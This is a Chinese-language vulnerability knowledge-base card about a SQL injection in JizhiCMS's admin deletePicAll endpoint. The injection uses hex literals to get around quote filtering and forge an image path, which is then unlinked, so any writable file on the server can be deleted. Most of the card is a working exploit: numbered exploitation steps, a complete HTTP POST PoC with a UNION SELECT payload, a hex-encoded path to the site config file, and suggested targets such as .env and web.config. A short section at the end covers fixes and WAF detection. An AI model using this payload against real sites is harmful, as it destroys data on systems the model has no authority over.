---
id: web-generic-file-inclusion-jizhicms-deletepicall-hex-sqli-unlink
title: 极致CMS 后台 deletePicAll：16 进制绕过引号过滤的 SQL 注入控制 litpic 路径实现任意文件删除
type: scenario
domain: web
path: web/generic/file-inclusion
technique: jizhicms-deletepicall-hex-sqli-litpic-unlink
tags:
- php
- jizhicms
- arbitrary-file-delete
- sqli
- hex-bypass
- unlink
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V922
  verified_at: '2026-11-17T19:51:50+08:00'
  notes: 已对照原文与图17-19核对：deletePicAll 的 frparam('data',1)→findAll('id in('.$data.')')→litpic 不含 http→file_exists('.'.litpic)→unlink→M('pictures')->delete 与图17 源码一致；图18 data=asd 的 id in(asd) 与图19 POST data=1412) union select 1..7,0x2E2F612E706870,9,10-- hh 及 var_dump（litpic='./a.php'，10 列）与卡片 PoC 完全吻合。原文用调试函数 ce 仅 var_dump，未展示 unlink 后文件消失；代码路径完整、卡片 confidence medium 已注明。后台控制器需管理员会话。未实测。另：原文存在一处前台存储型 XSS（release body）因未验证渲染，作者按半链跳过，判重合理。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-jizhicms-deletepicall-hex-sqli-unlink/
draft: false
kb_aliases:
- 极致CMS 任意文件删除
- deletePicAll 文件删除
- litpic unlink
- 16 进制绕过单引号过滤
---

## 一句话结论

极致CMS 管理端 `A\c\SysController::deletePicAll` 取 `data` 参数拼进 `M('pictures')->findAll('id in('.$data.')')`，对每行不含 http 的 `litpic` 执行 `unlink('.'.$v['litpic'])`；frparam 只过滤单双引号，可用 16 进制字面量构造 UNION SELECT 注入一行任意 `litpic`（如 `../target`），从而删除服务器任意可写文件。

## 原理

- `deletePicAll()`：`$data = $this->frparam('data',1);` 若非空则 `$pictures = M('pictures')->findAll('id in('.$data.')');`，遍历结果，`strpos($v['litpic'],'http')===false` 且 `file_exists('.'.$v['litpic'])` 时 `unlink('.'.$v['litpic'])`。
- `frparam('data',1)` 的过滤以去引号为主；SQL 注入上下文是 `IN(...)` 的数字列表，不需要引号也能构造，因此单双引号过滤不构成阻碍。
- 用 UNION SELECT 伪造一行：`data=1412) union select 1,2,3,4,5,6,7,0x2E2F612E706870,9,10-- hh`，其中 `0x2E2F612E706870` 是 `./a.php` 的十六进制；数据库把这行作为 pictures 记录返回，`litpic` 即攻击者指定路径的十六进制解码结果。
- 把 hex 换成目标文件的相对路径（如 `../config/config.php` 或上传目录外文件），`'.' . litpic` 拼接后 `file_exists` 为真即 `unlink` 删除。
- 删除后同一循环还会 `M('pictures')->delete(['id'=>$v['id']])`，但注入行的 id 可随意，不影响删除副作用；文章用调试函数 `ce`（仅 var_dump）展示 SQL 与注入结果，未直接展示 unlink 后的文件消失，故本卡标 confidence medium。

## 触发条件

- 目标为极致CMS，管理端 `admin.php/Sys/deletePicAll`（或同目录调试函数）可访问，通常需要管理员会话（A 目录为后台控制器）。
- 数据库为 MySQL，`IN(...)` 处拼接未参数化；应用池对目标文件有删除权限。
- 已知目标文件相对路径（可由报错/上传目录/源码结构推断）。

## 利用步骤

1. 登录后台或找到未鉴权的 Sys 控制器入口，确认 `deletePicAll` 可请求。
2. 先用 `data=asd` 观察 SQL 报错/日志：`SELECT * FROM jz_pictures WHERE id in(asd)`。
3. 构造 UNION SELECT，列数按 pictures 表字段数（示例 10 列）对齐，`litpic` 位置放目标路径的十六进制。
4. 提交请求，观察响应/文件系统；把目标换成 `web.config`、`.env`、日志或站点关键文件。
5. 若删除失败，检查相对路径基准（`.`.$litpic 相对当前工作目录/站点根）与文件权限，调整 `../` 层数。

## PoC

```http
POST /admin.php/Sys/deletePicAll HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <管理员会话>

data=1412) union select 1,2,3,4,5,6,7,0x2E2F612E706870,9,10-- hh
```

```text
0x2E2F612E706870 = "./a.php"（演示）
替换为 0x2e2e2f636f6e6669672f636f6e6669672e706870 等目标路径的十六进制
SQL: SELECT * FROM jz_pictures WHERE id in(1412) union select ...,0x...,...-- hh)
```

## 变体与关联

- 同 CMS 的其他列表/批量删除接口若同样把 `id in(...)` 交给 findAll，可用同一 hex 注入手法；删除类接口还可结合上传目录实现“删锁→重写”。
- 与 [[web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink]]、[[web-generic-file-inclusion-lmxcms-file-delete-fid-path-unlink]] 同属 PHP CMS 任意文件删除，但本卡路径来自 SQL 注入结果而非直接参数。
- 与同 CMS 的前台 SQL 注入卡同属 SQL 拼接问题，本卡着眼后台删除 sink。

## 检测与防御

- 修复：`IN` 列表强制整数化（explode + intval）或参数化；litpic 删除前用 `realpath` 限定在允许目录内，拒绝 `..`。
- 检测：WAF 对 `union select`、`0x` 长十六进制、`id in(` 参数告警；审计后台批量删除接口。
- 加固：应用池账号最小权限，仅对上传目录可删；关键文件与目录 ACL 保护，定期备份。
